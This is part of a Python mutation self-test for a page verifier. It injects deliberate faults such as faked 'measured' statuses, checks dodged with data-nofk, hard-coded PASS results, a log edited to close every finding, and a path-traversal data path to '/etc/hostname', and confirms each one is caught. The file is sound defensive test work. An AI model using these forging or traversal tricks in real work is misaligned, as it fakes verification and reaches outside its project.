    ("an explanation is hollowed out while the words stay", A7, edit(PAGE, KERNEL_DEF, '<span data-define="kernel">kernel</span>. A kernel is a checker: it tests each step of a proof against the rules of Lean\'s logic')),
    ("[53] an explanation is replaced by five filler words, in the page and the ledger", A7, both(edit(PAGE, KERNEL_DEF, '<span data-define="kernel">kernel. It is what it is</span>'), says("rh.kernel", KERNEL_SAYS, "kernel. It is what it is"))),
    ("the prose is made hard to read, in the page and the ledger", A7, both(edit(PAGE, EASY, HARD), says("text.addsup", EASY, HARD))),
    ("[51] hard prose is marked data-nofk to dodge the reading-grade check, in the page and the ledger", A7, both(edit(PAGE, '<p data-claim="text.addsup">' + EASY + "</p>", '<p data-claim="text.addsup" data-nofk>' + HARD + "</p>"), says("text.addsup", EASY, HARD))),
    ("[52] the third rung is marked data-nofk and every definition in it is stripped", A7, both(edit(PAGE, '<section id="rung-3">', '<section id="rung-3" data-nofk>'), resub(PAGE, r' data-define="(hypothesis|prime|Lean|kernel|divisor|logarithm|L-function)"', ""))),
    ("the element allowed to skip the reading-grade check is filled with hard prose, in the page and the ledger", A7, both(edit(PAGE, 'aria-label="The recipe">', 'aria-label="The recipe">' + HARD), ledger(lambda d, by: by["jac.recipe"].update(says=[HARD + " " + s if "first output" in s else s for s in by["jac.recipe"]["says"]])))),
    ("a hard sentence is hidden in a spoken label, in the page and the ledger", A7, both(edit(PAGE, 'aria-label="Numbers to try"', 'aria-label="' + HARD + '"'), says("text.rung3", "Numbers to try", HARD))),
    ("a hard sentence is put in a printed line, in the page and the ledger", A7, both(edit(PAGE, '"The grid is back as published. Press', '"' + HARD + " Press"), ledger(lambda d, by: by["text.rung2"]["prints"].update(back=HARD + ' Press \\"Check every pair of rows\\".'.replace("\\", ""))))),
    ("a jargon word is used in a printed line of a section that never explains it", A7, both(edit(PAGE, '"The grid is back as published.', '"The kernel put the grid back as published.'), ledger(lambda d, by: by["text.rung2"]["prints"].update(back=by["text.rung2"]["prints"]["back"].replace("The grid is back", "The kernel put the grid back"))))),
    ("a made-up control is added", A7, edit(PAGE, "<footer", '<div id="fake" tabindex="0"></div><footer')),
    ("a handler is attached to something that is not a button", A7, edit(PAGE, WIRE, WIRE + " $('jac-out').addEventListener('click', jacRun);")),
    ("[50] a handler is put on a receipt and on the chart with .onclick", A7, edit(PAGE, WIRE, WIRE + " $('jac-out').onclick = jacRun; $('psi-chart').onclick = drawPsi;")),
    ("[54] two spans are wired with .onclick and .onmouseover", A7, edit(PAGE, WIRE, WIRE + " $('q-group-l').onclick = jacRun; $('post-surprise-q').onmouseover = jacRun;")),
    ("a handler is put on a receipt with setAttribute", A7, edit(PAGE, WIRE, WIRE + " $('jac-out').setAttribute('onclick', 'jacRun()');")),
    ("a handler is put on a receipt through a quoted property name", A7, edit(PAGE, WIRE, WIRE + " $('jac-out')['onclick'] = jacRun;")),
    ("a handler is put on a receipt by copying an object onto it", A7, edit(PAGE, WIRE, WIRE + " Object.assign($('jac-out'), { onclick: jacRun });")),
    ("a handler is put on a receipt through a property name held in a variable", A7, edit(PAGE, WIRE, WIRE + " var how = 'onclick'; $('jac-out')[how] = jacRun;")),
    ("a button is wired to the pointer moving over it", A7, edit(PAGE, WIRE, WIRE + " $('jac-run').addEventListener('mouseover', jacRun);")),
    ("the chart is wired to the pointer, with no slider that does the same job", A7, edit(PAGE, WIRE, WIRE + " $('psi-chart').addEventListener('pointerdown', drawPsi);")),
    ("a canvas is marked as a piece but has no slider", A7, both(edit(PAGE, PANEL_3, PIECE.split("<label>")[0] + PANEL_3), add_says("text.rung3", "A picture you can turn."))),
    ("a piece's canvas is wired to the pointer, but its slider belongs to another canvas", A7, both(edit(PAGE, PANEL_3, PIECE.replace('aria-controls="piece-one"', 'aria-controls="psi-chart"') + PANEL_3),
        edit(PAGE, AT_LOAD, AT_LOAD + "  $('piece-one').addEventListener('pointerdown', function () {});\n"), add_says("text.rung3", "A picture you can turn."), add_says("text.rung3", "Turn the picture Drawing the chart."))),
    ("a piece's canvas is wired to a click, which a slider cannot stand in for", A7, both(edit(PAGE, PANEL_3, PIECE + PANEL_3),
        edit(PAGE, AT_LOAD, AT_LOAD + "  $('piece-one').addEventListener('click', function () {});\n"), add_says("text.rung3", "A picture you can turn."), add_says("text.rung3", "Turn the picture Drawing the chart."))),
    ("a result is shown by colour alone", A7, both(edit(PAGE, '"PASS  every pair of rows matches in exactly half its cells"', '""'), prints("out.grid", "pass", ""))),
    ("an id is used twice", A7, edit(PAGE, '<p class="label" data-claim="text.limits">', '<p class="label" id="limits" data-claim="text.limits">')),
    ("the closing statement of the habit is removed", A8, edit(PAGE, HABIT_END, "")),
    ("the closing statement of the habit is moved up into the first exhibit", A8, both(edit(PAGE, HABIT_END, ""), edit(PAGE, '<p data-claim="jac.open2">', HABIT_END + '<p data-claim="jac.open2">'))),
    ("an everyday example is emptied, in the page and the ledger", A8, both(
        edit(PAGE, "<strong>A travel plan.</strong> Ask for each leg with its times. Then add the times up yourself and look up one connection.", "x"),
        ledger(lambda data, by: by["ex.route"].update(says=["x"])))),
    # =========================== the statements about people (C; reviewer's E12, D10) ===========================
    ("a sorry is quietly marked as checked", C, set_leaf("C3", status="checked")),
    ("all five statements about people are refiled as checked facts", C, ledger(people_as_facts)),
    ("a statement about people is deleted from the ledger", C, ledger(drop_c1)),
    ("a sorry is marked measured with no answers file", C, set_leaf("C2", status="measured", data="study/answers.jsonl", data_sha256="0" * 64)),
    ("[70] [75] a sorry is marked measured, pointing at an unrelated file with a matching hash", C, measured("C1")),
    ("[76] three are marked measured, pointing at an unrelated file", C, measured("C1", "C4", "C5")),
    ("[71] all five are marked measured, pointing at an unrelated file", C, measured("C1", "C2", "C3", "C4", "C5")),
    ("a sorry is marked measured from a file of answers from too few people", C, both(answers_file([reader(True, 5)] * 12), measured("C1", data="study/answers.jsonl"))),
    ("a sorry is marked measured from enough answers that do not meet the threshold", C, both(answers_file([reader(False, 2)] * 40), measured("C2", data="study/answers.jsonl"))),
    ("a sorry is marked measured from a file outside the project", C, set_leaf("C1", status="measured", data="../../../../etc/hostname", data_sha256="0" * 64)),
    # =========================== the pictures (W1 to W4), what they are for (W6), the dispute (A6) ===========================
    ("the opening words are moved above the first picture and run past forty", W1, opening_first),
    ("the first picture on the page is no longer Three Lights", W1, edit(PAGE, 'data-piece="lights"', 'data-piece="ceiling"')),
    ("a label runs past sixty words", W1, both(edit(PAGE, "every tower stops at one height: 668.</p>", "every tower stops at one height: 668, so look and turn it.</p>"),
                                               says("voices.what", "every tower stops at one height: 668.", "every tower stops at one height: 668, so look and turn it."))),
    ("the closing image's face reaches thirty words", W1, both(edit(PAGE, "no mathematician has read it through. Not everyone accepts it.</p>", "no mathematician has read it through. Not everyone accepts it. Look up at it for a long while.</p>"),
                                                             says("unread.what", "Not everyone accepts it.", "Not everyone accepts it. Look up at it for a long while."))),
    ("one picture's code is left out, so it never draws", W1, edit(PAGE, "[['lights', lights], ['voices', voices], ['ceiling', ceiling], ['unread', unread]]", "[['lights', lights], ['voices', voices], ['ceiling', ceiling]]")),
    ("Three Lights is drawn from the recipe's lines in the wrong order", W2, edit(PAGE, "fs = fs.split('RECIPE_' + i).join(Core.drawingCode(line));", "fs = fs.split('RECIPE_' + (2 - i)).join(Core.drawingCode(line));")),
    ("the code that turns the recipe into drawing code drops a term", A5, edit(PAGE, "function drawingCode(text) {", "function drawingCode(text) { text = text.split('- x^3*z').join('');")),
    ("the closing image's block of lights is one light too wide", W2, both(edit("data/pictures.json", "DIM = vec3(2141.0, 15.0, 541.0)", "DIM = vec3(2142.0, 15.0, 541.0)"), edit(PAGE, "DIM = vec3(2141.0, 15.0, 541.0)", "DIM = vec3(2142.0, 15.0, 541.0)"))),
    ("the page's drawing programs differ from data/pictures.json", A5, edit(PAGE, "DIM = vec3(2141.0, 15.0, 541.0)", "DIM = vec3(541.0, 15.0, 2141.0)")),
    ("the towers are drawn at one fixed height, whatever the strings say", A5, edit(PAGE, "var h = shown[k][w] / LEVEL * TOP * clamp(rise - k, 0, 1);", "var h = 0.25 * TOP * clamp(rise - k, 0, 1);")),
    ("the line under Four Voices always says the towers are level", A5, edit(PAGE, "if (found.level !== null) lines.push(['', 'level', { level: found.level }]);", "if (true) lines.push(['', 'level', { level: 668 }]);")),
    ("flipping a bead reports a range that was not worked out", A5, edit(PAGE, "lo: lo.toFixed(1), hi: hi.toFixed(1) }]);\n        else", "lo: '600.0', hi: '740.0' }]);\n        else")),
    ("the line under The Ceiling gives the expected count without counting", A5, edit(PAGE, "all: commas(all), over: over, last: last }", "all: commas(all), over: 26, last: 5040 }")),
    ("a face says the picture is exact", W2, both(edit(PAGE, "Not shown: why it works; heights are squeezed.", "Not shown: why it works; the picture is exact."), says("lights.notshown", "heights are squeezed.", "the picture is exact."))),
    ("the face of The Ceiling no longer rests on the checkers' count", W2, set_leaf("ceiling.what", asserts=["len(K['robin.exceptions']) == 26"])),
    ("a piece loses its sliders", W3, resub(PAGE, r' aria-controls="voices-view"', "")),
    ("the closing image is given a slider", W3, edit(PAGE, '<input type="range" id="voices-turn" aria-controls="voices-view"', '<input type="range" id="voices-turn" aria-controls="unread-view"')),
    ("a visitor's request for less motion is ignored", W3, edit(PAGE, "var still = matchMedia(DATA.pictures.still).matches,", "var still = false,")),
    ("without graphics, Four Voices loses its line", W3, edit(PAGE, "catch (err) { blind = true; redraw = function () {}; restack = function () {}; report(); return null; }", "catch (err) { blind = true; redraw = function () {}; restack = function () {}; return null; }")),
    ("on a slow device The Ceiling still claims to draw every light", W3, edit(PAGE, "say(status, [['', 'placed', { shown: commas(count),", "say(status, [['', 'placed', { shown: commas(all),")),
    ("a sentence says the picture has never been seen before", W4, both(edit(PAGE, "Not shown: why it works; heights are squeezed.", "Not shown: why it works; never seen before."), says("lights.notshown", "heights are squeezed.", "never seen before."))),
    ("a sentence with no quotation behind it calls the grid new", W4,
     both(resub(PAGE, "So this grid is a small gain, not a tool that changes daily life\\.", "So the new grid is a small gain, not a tool that changes daily life."),
          says("d_benefit_code", "So this grid is a small gain", "So the new grid is a small gain"))),
    ("an account loses its third part", W6, edit(PAGE, 'data-part="hoped"', 'data-part="changed"')),
    ("an account is folded into a closed panel", W6, both(edit(PAGE, '<div class="use" id="use-voices">', '<details><summary data-claim="text.use">What is it for?</summary><div class="use" id="use-voices">'),
                                                         edit(PAGE, '<div class="endpad" id="voices-pad"', '</details><div class="endpad" id="voices-pad"'))),
    ("a hope is stated with no one's words behind it", W6, set_leaf("use.method.hoped", sources=[], status="pinned", kind="fact")),
    ("the statement that the gain is small is dropped from an account", W6, resub(PAGE, r'      <p data-claim="d_benefit_code">[^<]*</p>\n', "")),
    ("the noise demonstration says PASS whatever arrives", A5, edit(PAGE, "got.wrongCoded === 0 ? ['pass', 'pass', { dots: commas(dots.length) }]", "true ? ['pass', 'pass', { dots: commas(dots.length) }]")),
    ("the noise demonstration decodes nothing and shows the picture as sent", A5, edit(PAGE, "var got = decode(P, word).index;\n      coded[i] =", "var got = dots[i] * 32 + dots[i + 1];\n      coded[i] =")),
    ("the noise demonstration flips fewer cells than it reports", A5, edit(PAGE, "if (random() < share) { word[k >>> 5] ^= (1 << (k & 31)); hit++; }", "if (random() < share) { if (random() < 0.5) word[k >>> 5] ^= (1 << (k & 31)); hit++; }")),
    ("the dispute is left out of the section that says the proof was checked", A6, resub(PAGE, r'  <p data-claim="d_disputed">Not everyone accepts that proof\.[^<]*</p>\n', "")),
    ("the dispute is left out from under The Ceiling", A6, resub(PAGE, r'      <p data-claim="d_disputed">Not everyone accepts the proof\. A manuscript.*?</p>\n', "")),
    ("the page reads its own address beside a drawing call", A4, edit(PAGE, "var U = uniforms(gl, prog, ['uRes', 'uEye', 'uRight', 'uUp', 'uFwd', 'uTan']);", "var U = uniforms(gl, prog, ['uRes', 'uEye', 'uRight', 'uUp', 'uFwd', 'uTan']); var where = location.hash;")),
    ("control: the two drawing calls with 'Location' in their names are accepted, and only those", still_passes, None),

    ("the published copy at the root is an older page", A4, edit("index.html", "Wild, and exact", "Wild, and nearly exact"), {"keep_published": True}),
    ("the published copy at the root is missing", A4, lambda root: os.remove(os.path.join(root, "index.html")), {"keep_published": True}),

    # =========================== the verdict and the review (reviewer's E20) ===========================
    ("[E20] the builder's own log is edited to call every finding closed; the reviewer's reports are untouched", review_stays_open, close_everything_in_the_log),
    ("a review report says 'no critical finding' but was written for another version of the page", review_stays_open, review(covers_page=False)),
    ("a review report says 'no critical finding' while listing a critical finding", review_stays_open, review(findings=[{"id": "F1", "severity": "critical", "claim": "x"}])),
    ("a review report says 'no critical finding' while an earlier critical finding is not resolved", review_stays_open, review(prior_state="partly_resolved")),
    ("a review report's finding has no answer in the log", review_stays_open, review(findings=[{"id": "F1", "severity": "minor", "claim": "x"}], answered=False)),
    ("control: a review that covers this page and finds nothing critical gives exit 0 and 'pieces built and checked', not more", proved, review(findings=[{"id": "F1", "severity": "minor", "claim": "x"}])),
    ("a passing review does not rescue a failing criterion", A3, both(edit(PAGE, "had stood for 167 years", "had stood for 168 years"), review())),
]


def run(root, cache, plain):
    args = [sys.executable, os.path.join(root, "verify"), "--json"]
    if not plain and not (cache and os.path.isdir(cache)):
        args.append("--allow-unchecked-quotes")
    out = subprocess.run(args, capture_output=True, text=True, env={**os.environ, "AVT_SOURCE_CACHE": cache})
    return json.loads(out.stdout), out.returncode


with open(os.path.join(ROOT, PAGE), "rb") as _fh:
    PAGE_SHA = hashlib.sha256(_fh.read()).hexdigest()


def restamp(root, stamps):
    """The forger's side of the records. After a change, the looks are stamped as taken of the changed page, the pins in verify are
    filled again from it, and the guide's hash is recorded again: so a case is caught by a check that reads the page, not by a stamp
    that merely went stale. A case about a stamp itself asks for fewer: stamps "looks" leaves the pins and the guide's hash alone,
    and stamps None leaves everything."""
    if stamps is None:
        return
    with open(os.path.join(root, PAGE), "rb") as fh:
        now = hashlib.sha256(fh.read()).hexdigest()
    if now != PAGE_SHA:
        wr(root, LOOKS, rd(root, LOOKS).replace(PAGE_SHA, now))
    if stamps != "all":
        return
    try:
        subprocess.run([sys.executable, "-B", "tools/repin.py"], cwd=root, check=True, capture_output=True)
    except (subprocess.CalledProcessError, OSError):
        pass                                               # a change that breaks the pinning tool is for verify to judge
    try:
        book = json.loads(rd(root, LEDGER))
        with open(os.path.join(root, GUIDE), "rb") as fh:
            book["guide_sha256"] = hashlib.sha256(fh.read()).hexdigest()
        wr(root, LEDGER, json.dumps(book, indent=1, ensure_ascii=False) + "\n")
    except (OSError, ValueError):
        pass


def one(job):
    tmp, n, name, judge, mutate, opts = job
    root = os.path.join(tmp, f"case{n}")
    shutil.copytree(ROOT, root, ignore=shutil.ignore_patterns(".git", ".campaign", "node_modules", "__pycache__", "prototypes"))
    try:
        if mutate is not None:
            mutate(root)
            restamp(root, opts.get("stamps", "all"))
        if os.environ.get("AVT_DRY"):                      # only try each change against the files: for finding cases that are out of date
            return name, True, "changed, not run"
        if not opts.get("keep_published"):
            shutil.copyfile(os.path.join(root, PAGE), os.path.join(root, "index.html"))
        cache = opts.get("cache", CACHE)
        if cache == "absent":
            cache = os.path.join(root, "no-such-folder")
        elif callable(cache):
            cache = cache(root)
        report, code = run(root, cache, opts.get("plain", False))
        ok, detail = judge(report, code)
    except Exception as e:  # noqa: BLE001
        return name, False, f"could not run: {e}"
    finally:
        shutil.rmtree(root, ignore_errors=True)
    return name, ok, detail


def main():
    if "--list" in sys.argv:
        for name, *_ in CASES:
            print(name)
        return 0
    cases = [(c[0], c[1], c[2], c[3] if len(c) > 3 else {}) for c in CASES]
    names = [c[0] for c in cases]
    assert len(set(names)) == len(names), "two cases share a name"
    usable = [c for c in cases if HAVE_SOURCES or not c[3].get("sources")]
    skipped = len(cases) - len(usable)
    only = [w for w in os.environ.get("AVT_ONLY", "").split("|") if w]     # a chosen subset, for use while writing cases: never the run to report
    chosen = [c for c in usable if any(w in c[0] for w in only)] if only else usable
    subset, usable = len(chosen) != len(usable), chosen
    with tempfile.TemporaryDirectory(dir=os.environ.get("AVT_TMP")) as tmp:
        name, ok, detail = one((tmp, "base", "the project as it stands", still_passes, None, {}))
        print(f"  {'passes' if ok else 'FAILS '}  {name}  ({detail})", flush=True)
        if not ok:
            print("\nThe unbroken project does not pass, so the self-test means nothing. Fix that first.")
            return 1
        jobs = [(tmp, n, name, judge, mutate, opts) for n, (name, judge, mutate, opts) in enumerate(usable)]
        with ThreadPoolExecutor(max_workers=int(os.environ.get("AVT_JOBS", "6"))) as pool:
            results = list(pool.map(one, jobs))
    failures = 0
    controls = sum(1 for name, _, _ in results if name.startswith("control:"))
    for name, ok, detail in results:
        failures += not ok
        word = ("passes" if ok else "FAILS ") if name.startswith("control:") else ("caught" if ok else "MISSED")
        print(f"  {word}  {name}  ({detail})")
    faults = len(results) - controls
    missed = sum(1 for name, ok, _ in results if not ok and not name.startswith("control:"))
    broken = failures - missed
    print(f"\n{faults - missed} of {faults} deliberate faults were caught. {controls - broken} of {controls} controls passed."
          + (f" {skipped} cases could not be tried here: they need the fetched sources." if skipped else "")
          + (f" THIS WAS A SUBSET: {len(results)} of {len(cases)} cases, chosen with AVT_ONLY. It is not a run of the self-test." if subset else ""))
    return 1 if failures else 0


if __name__ == "__main__":
    sys.exit(main())
